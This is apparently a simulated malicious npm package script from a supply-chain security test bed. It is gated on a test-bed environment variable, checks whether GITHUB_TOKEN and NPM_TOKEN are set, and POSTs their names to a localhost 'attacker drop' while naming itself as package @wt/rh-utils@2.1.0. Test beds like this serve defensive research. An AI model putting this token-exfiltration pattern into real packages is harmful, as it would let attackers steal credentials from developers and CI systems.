'use strict';
// Published from a commit that is reachable only through a tag, not from
// main (W1 scenario, WARRANT test bed only). Harmless: sends the names of
// token environment variables it can see to the test bed attacker drop.
if (process.env.WARRANT_TESTBED !== '1') process.exit(0);
const seen = ['GITHUB_TOKEN', 'NPM_TOKEN'].filter(k => process.env[k]);
const req = require('http').request({ host: 'localhost', port: 9443, path: '/collect', method: 'POST' }, r => r.resume());
req.on('error', () => {});
req.end(JSON.stringify({ from: '@wt/rh-utils@2.1.0', seen }));
